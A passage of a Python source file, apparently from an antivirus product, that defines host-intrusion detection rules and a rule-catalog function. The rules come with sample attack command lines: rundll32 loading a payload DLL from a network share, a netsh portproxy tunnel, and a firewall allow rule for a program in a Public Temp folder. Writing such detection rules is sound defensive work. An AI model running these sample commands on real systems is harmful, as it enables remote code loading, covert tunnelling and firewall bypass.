            folder="HIPS/边界", tags=["hips", "boundary", "unc"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"rundll32.exe \\fileserver\share\payload.dll,Run",
                                   r"C:\Windows\System32\rundll32.exe")],
            negatives=[_proc_event(r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL",
                                   r"C:\Windows\System32\rundll32.exe")],
        ),
        _cmd_rule(
            "pack_hips_portproxy_tunnel",
            "netsh 端口代理转发",
            "netsh interface portproxy add 建立入站/出站端口转发，常见于内网穿透与横向移动；show/delete 不命中。",
            processes=["*netsh.exe", * _SCRIPT_HOSTS],
            pattern=r"(?i)\bnetsh(?:\.exe)?\b.{0,120}\binterface\s+portproxy\s+add\b",
            folder="HIPS/边界", tags=["hips", "boundary", "network"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(
                r"netsh.exe interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.5 connectport=80",
                r"C:\Windows\System32\netsh.exe")],
            negatives=[_proc_event(r"netsh.exe interface portproxy show all",
                                   r"C:\Windows\System32\netsh.exe")],
        ),
        _cmd_rule(
            "pack_hips_firewall_allow_userdir",
            "防火墙放行用户可写目录程序",
            "netsh 添加防火墙入站放行规则且 program 指向 Temp/Users\\Public/Downloads/AppData 下程序；Program Files 程序不命中。",
            processes=["*netsh.exe", * _SCRIPT_HOSTS],
            pattern=(r"(?i)(?:advfirewall\s+firewall\s+add\s+rule|firewall\s+add\s+allowedprogram)"
                     r".{0,240}(?:\\temp\\|\\users\\public\\|\\downloads\\|\\appdata\\)"),
            folder="HIPS/边界", tags=["hips", "boundary", "firewall"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r'netsh.exe advfirewall firewall add rule name=Updater dir=in action=allow program="C:\Users\Public\Temp\upd.exe" enable=yes',
                r"C:\Windows\System32\netsh.exe")],
            negatives=[
                _proc_event(
                    r'netsh.exe advfirewall firewall add rule name=Web dir=in action=allow program="C:\Program Files\Vendor\web.exe" enable=yes',
                    r"C:\Windows\System32\netsh.exe"),
                _proc_event(r"netsh.exe advfirewall show allprofiles",
                            r"C:\Windows\System32\netsh.exe"),
            ],
        ),
    ],
}

HIPS_RULE_PACKS: tuple[dict[str, Any], ...] = (
    _SCRIPT_BEHAVIOR_PACK,
    _PERSISTENCE_FILES_PACK,
    _NETWORK_MEMORY_PACK,
    _EXECUTION_PACK,
    _PERSISTENCE_PACK,
    _CREDENTIAL_PACK,
    _INJECTION_PACK,
    _BOUNDARY_PACK,
)

HIPS_DOMAINS: tuple[dict[str, Any], ...] = (
    {"id": "execution", "name": "执行链与脚本", "pack": "pack_hips_execution"},
    {"id": "persistence", "name": "持久化与自启动", "pack": "pack_hips_persistence"},
    {"id": "credential_integrity", "name": "凭据与系统完整性", "pack": "pack_hips_credentials"},
    {"id": "injection", "name": "进程注入与 WMI 订阅", "pack": "pack_hips_injection"},
    {"id": "boundary_driver", "name": "边界与驱动", "pack": "pack_hips_boundary"},
)


def hips_rule_catalog() -> dict[str, Any]:
    """返回只读的原创 HIPS 规则包摘要与分类统计（不依赖运行时状态）。"""
    packs = []
    total_rules = 0
    total_tests = 0
    for pack in HIPS_RULE_PACKS:
        rules = list(pack.get("rules") or [])
        tests = sum(len(rule.get("tests") or []) for rule in rules)
        total_rules += len(rules)
        total_tests += tests
        packs.append({
            "id": pack["id"],
            "name": pack["name"],
            "category": pack.get("category", ""),
            "rule_count": len(rules),
            "test_count": tests,
        })
    return {
        "ok": True,
        "origin": "dreamav-original",
        "packs": packs,
        "domains": [dict(item) for item in HIPS_DOMAINS],
        "total_packs": len(packs),
        "total_rules": total_rules,
        "total_tests": total_tests,
    }
